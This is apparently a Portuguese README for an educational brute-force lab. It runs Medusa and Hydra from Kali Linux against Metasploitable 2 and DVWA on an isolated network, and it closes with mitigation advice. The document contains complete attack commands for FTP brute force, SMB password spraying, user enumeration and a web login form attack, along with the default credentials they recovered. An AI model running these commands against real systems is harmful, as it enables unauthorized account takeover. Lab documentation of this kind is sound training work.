# Laboratório de Ataques de Força Bruta com Kali Linux e Medusa

## ⚠️ Aviso Legal

Este projeto foi desenvolvido **exclusivamente para fins educacionais** em um ambiente de laboratório isolado (rede Host-Only). As técnicas demonstradas aqui não devem ser utilizadas em sistemas reais sem autorização prévia por escrito. O autor não se responsabiliza pelo uso indevido deste material.

## 🎯 Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB).
- Utilizar o Kali Linux e ferramentas como Medusa, Hydra e Enum4linux.
- Documentar processos técnicos de auditoria de segurança.
- Propor medidas de mitigação para as vulnerabilidades exploradas.

## 🖥️ Configuração do Ambiente

O laboratório foi montado utilizando o VirtualBox com uma rede isolada (Host-Only) na faixa `192.168.56.0/24`.

- **Atacante:** Kali Linux (`192.168.56.103`)
- **Alvo:** Metasploitable 2 (`192.168.56.102`)

### Enumeração Inicial

Foi realizado um scan com Nmap para identificar os serviços rodando no alvo:
`nmap -sV -p 21,22,80,139,445 192.168.56.102`
*Resultado: Portas FTP, SSH, HTTP e SMB abertas.*

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem4.png

## 🎯 Cenários de Ataque

### 1. Força Bruta em FTP (Medusa)

Ataque de dicionário utilizando listas simples para descobrir credenciais padrão do serviço FTP.

**Comando executado:**

medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -n 21 -t 4 -f

Resultado: Credencial encontrada (msfadmin:msfadmin).

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem5.png

Conexão com dados encontrados FTP

**Comando executado:**

ftp 192.168.56.102

Resultado: Login com sucesso

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem6.png


## 2. Password Spraying em SMB

Técnica que testa uma única senha comum contra vários usuários para evitar bloqueios de conta. Primeiro, foi realizada a enumeração de usuários.

Enumeração:

enum4linux -U 192.168.56.102 | tee results/smb_users_raw.txt

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem7.png

Ataque (Spraying):

medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p msfadmin -M smbnt -t 2
Resultado: Acesso administrativo concedido à conta msfadmin.

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem14.png
Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem16.png

## 3. Força Bruta em Formulário Web (DVWA)
O DVWA foi configurado no nível de segurança "Low" para permitir automação. Devido a limitações do Medusa com formulários complexos, utilizou-se o Hydra.

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem19.png

Comando executado:

hydra -l admin -P wordlists/passwords.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -V
Resultado: Credencial encontrada (admin:password).

Imagem Ilustrativa: https://github.com/ISAGOGE-TECNOLOGIA/kali-medusa-bruteforce-lab/blob/main/images/Imagem20.png


## 🛡️ Recomendações de Mitigação

Para proteger os sistemas contra esses tipos de ataques, as seguintes medidas devem ser implementadas:

Política de Senhas Fortes: Exigir senhas complexas e proibir credenciais padrão (como msfadmin).

Bloqueio de Conta / Rate Limiting: Bloquear temporariamente o IP ou a conta após um número de tentativas falhas (ex: 5 tentativas).

Autenticação Multifator (MFA): Implementar MFA em todos os acessos administrativos.

Desativar Protocolos Inseguros: Substituir o FTP por SFTP/FTPS.

Monitoramento de Logs: Utilizar ferramentas como Fail2Ban e SIEMs para detectar padrões de Password Spraying (muitas falhas de login em contas diferentes a partir de um mesmo IP).

## 📂 Estrutura do Repositório

/wordlists: Listas de usuários e senhas utilizadas.

/scripts: Scripts em Bash para automação dos ataques.

/results: Saídas brutas geradas pelas ferramentas.

/images: Capturas de tela das evidências.
